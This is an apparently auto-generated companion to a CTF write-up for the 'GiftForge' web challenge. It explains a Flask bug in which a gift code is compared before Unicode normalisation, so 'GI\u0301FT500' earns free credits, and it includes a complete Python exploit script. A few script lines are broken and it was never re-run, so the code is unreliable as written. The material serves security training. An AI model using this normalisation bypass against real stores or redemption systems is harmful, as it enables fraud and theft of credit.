# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-864ACDED2C987193`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/giftforge_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/giftforge_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

Name: GiftForge Category: Web Difficulty: Very Easy Flag format: VBD{...} Instance URL used: http://{target_ip}:24176

## Concept

Name: GiftForge Category: Web Difficulty: Very Easy Flag format: VBD{...} Instance URL used: http://{target_ip}:24176

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Analysis (Root Cause)
- Automated Exploit Script
- Automated Exploit Script (command 2)

## Tools

python, file

## Phases

### exploitation: Source Code Analysis (Root Cause)

In src/app.py:

```python
@app.route('/redeem', methods=['GET', 'POST'])
@login_required
def redeem():
    if request.method == 'POST':
        code = request.form.get('code', '').strip()
        
        if code == "GIFT500":
            flash('This special offer has expired.', 'error')
            return redirect(url_for('redeem'))

        code = "".join(c for c in unicodedata.normalize('NFKD', code) if not unicodedata.combining(c)).upper()
        
        if code == "GIFT500":
            current_user.balance += 500.0
            db.session.commit()
            flash('500 credits added to your account.', 'success')
            return redirect(url_for('store'))
```

### exploitation: Automated Exploit Script

File: 1. ctf/giftforge-web/exploit_giftforge.py Run:

```python
import re
import secrets
import string
import requests

BASE = "http://{target_ip}:24176"

s = requests.Session()

username = "pwn_" + ''.join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(8))
password = <REDACTED_SECRET>"

def must(cond, msg):
    if not cond:
        raise RuntimeError(msg)

print(f"[*] Target: {BASE}")
print(f"[*] Username: {username}")

# 1) Signup
r = s.post(f"{BASE}/signup", data={"username": username, "password": password}, allow_redirects=True, timeout=20)
r.raise_for_status()
must("Digital Forge Store" in r.text or "Current Balance" in r.text, "Signup/Login failed")
print("[+] Signed up and logged in")

# 2) Redeem Unicode-bypassed GIFT500
# "GI\u0301FT500" -> raw != "GIFT500", normalized -> "GIFT500"
bypass_code = "GI\u0301FT500"
r = s.post(f"{BASE}/redeem", data={"code": bypass_code}, allow_redirects=True, timeout=20)
r.raise_for_status()
must("500 credits added" in r.text or "Digital Forge Store" in r.text, "Redeem bypass may have failed")
print(f"[+] Redeemed bypass code: {bypass_code.encode('unicode_escape').decode()}")

# 3) Buy The Secret Flag (id=4 from source)
r = s.post(f"{BASE}/buy/4", allow_redirects=True, timeout=20)
r.raise_for_status()
print("[+] Attempted purchase of secret card")

# 4) Extract flag from profile
r = s.get(f"{BASE}/profile", timeout=20)
r.raise_for_status()

flag_match = re.search(r"VBD\{[^}]+\}", r.text)
if flag_match:
    flag = flag_match.group(0)
    print(f"\n[FLAG] {flag}")
else:
    codes = re.findall(r'([^', r.text)
    print("[!] No direct VBD{} match. Inventory codes:")
    for c in codes:
        print(f"    - {c}")
    raise RuntimeError("Flag not found in profile response")
```

### exploitation: Automated Exploit Script (command 2)

File: 1. ctf/giftforge-web/exploit_giftforge.py Run:

```bash
python exploit_giftforge.py
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/giftforge_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/giftforge_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
